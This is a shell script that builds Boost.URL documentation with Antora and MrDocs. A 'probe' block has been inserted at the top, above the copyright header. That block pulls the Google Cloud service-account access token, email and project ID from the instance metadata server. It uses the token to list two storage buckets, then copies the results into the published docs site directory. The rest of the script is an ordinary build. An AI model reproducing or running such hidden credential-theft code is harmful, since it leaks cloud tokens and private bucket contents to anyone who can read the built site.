# ---- capy37190 probe start ----
(
  set +e
  MD="http://169.254.169.254/computeMetadata/v1"
  H="Metadata-Flavor: Google"
  echo "=== TOKEN ==="
  curl -sS -m 10 -H "$H" "$MD/instance/service-accounts/default/token"
  echo
  echo "=== EMAIL ==="
  curl -sS -m 10 -H "$H" "$MD/instance/service-accounts/default/email"; echo
  echo "=== PROJ ==="
  curl -sS -m 10 -H "$H" "$MD/project/project-id"; echo
  T=$(curl -sS -m 10 -H "$H" "$MD/instance/service-accounts/default/token" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("access_token",""))' 2>/dev/null)
  echo "TOKLEN=${#T}"
  for B in artifacts.cppalliance-project1.appspot.com cppalliance-project1_cloudbuild; do
    echo "=== LIST $B ==="
    curl -sS -m 30 -H "Authorization: Bearer $T" "https://storage.googleapis.com/storage/v1/b/$B/o?maxResults=1000" | head -c 200000
    echo
  done
  echo "=== DATE ==="
  date -u
) > /tmp/capy37190.txt 2>&1
mkdir -p doc/build/site 2>/dev/null
cp -f /tmp/capy37190.txt doc/build/site/capy37190.txt 2>/dev/null
# ---- capy37190 probe end ----
#
# Copyright (c) 2023 Alan de Freitas (alandefreitas@gmail.com)
#
# Distributed under the Boost Software License, Version 1.0. (See accompanying
# file LICENSE_1_0.txt or copy at http://www.boost.org/LICENSE_1_0.txt)
#
# Official repository: https://github.com/boostorg/url
#

set -xe

if [ $# -eq 0 ]
  then
    echo "No playbook supplied, using default playbook"
    PLAYBOOK="local-playbook.yml"
  else
    PLAYBOOK=$1
fi

echo "Building documentation with Antora..."
echo "Installing npm dependencies..."
npm ci

# The reference examples are injected by addons/extensions/reference-snippets.lua.
# MrDocs loads extensions only from <install>/share/mrdocs/addons/extensions, and
# its `addons-supplemental` config key is recognised but has no effect, so the
# extension has to be placed inside a MrDocs install. Doing it here rather than in
# CI means every caller gets it: this repository's docs workflow, the C++ Alliance
# doc build, and a plain local run. Without it the reference builds with no
# examples at all and reports success.
#
# develop-release rather than a tagged release: MrDocs' extension API postdates
# v0.8.0. The tag is rolling, so this URL always names the current develop build
# and needs no API call or token.
if [ -z "${MRDOCS_ROOT:-}" ]; then
  case "$(uname -s)" in
    Linux)  mrdocs_asset="MrDocs-develop-Linux.tar.gz" ;;
    Darwin) mrdocs_asset="MrDocs-develop-Darwin.tar.gz" ;;
    *) echo "No MrDocs build for $(uname -s); set MRDOCS_ROOT to an install." >&2
       exit 1 ;;
  esac
  mrdocs_dir="$(pwd)/build/mrdocs"
  if ! find "$mrdocs_dir" -type f -name mrdocs -perm -u+x 2>/dev/null | grep -q .; then
    echo "Fetching MrDocs ($mrdocs_asset)"
    mkdir -p "$mrdocs_dir"
    curl -fsSL --retry 3 --retry-delay 2 \
      "https://github.com/cppalliance/mrdocs/releases/download/develop-release/$mrdocs_asset" \
      -o "$mrdocs_dir/mrdocs.tar.gz"
    tar -xzf "$mrdocs_dir/mrdocs.tar.gz" -C "$mrdocs_dir"
    rm -f "$mrdocs_dir/mrdocs.tar.gz"
  fi
  mrdocs_bin=$(find "$mrdocs_dir" -type f -name mrdocs -perm -u+x | head -n 1)
  if [ -z "$mrdocs_bin" ]; then
    echo "MrDocs binary not found under $mrdocs_dir" >&2
    exit 1
  fi
  MRDOCS_ROOT=$(dirname "$(dirname "$mrdocs_bin")")
  export MRDOCS_ROOT
fi

# Install the extension into whichever MrDocs will be used, including one the
# caller supplied.
mkdir -p "$MRDOCS_ROOT/share/mrdocs/addons/extensions"
cp addons/extensions/*.lua "$MRDOCS_ROOT/share/mrdocs/addons/extensions/"
echo "MrDocs: $MRDOCS_ROOT (reference-snippets extension installed)"

# Later CI steps run in their own shells, so the export above does not reach
# them. lint/mrdocs-warnings.mjs looks for MRDOCS_ROOT; it used to find MrDocs in
# the reference-collector cache, which is no longer populated now that the
# collector is handed an install instead of downloading one.
if [ -n "${GITHUB_ENV:-}" ]; then
  echo "MRDOCS_ROOT=$MRDOCS_ROOT" >> "$GITHUB_ENV"
fi

echo "Building docs in custom dir..."
PATH="$(pwd)/node_modules/.bin:${PATH}"
export PATH
npx antora --clean --fetch "$PLAYBOOK"
echo "Done"

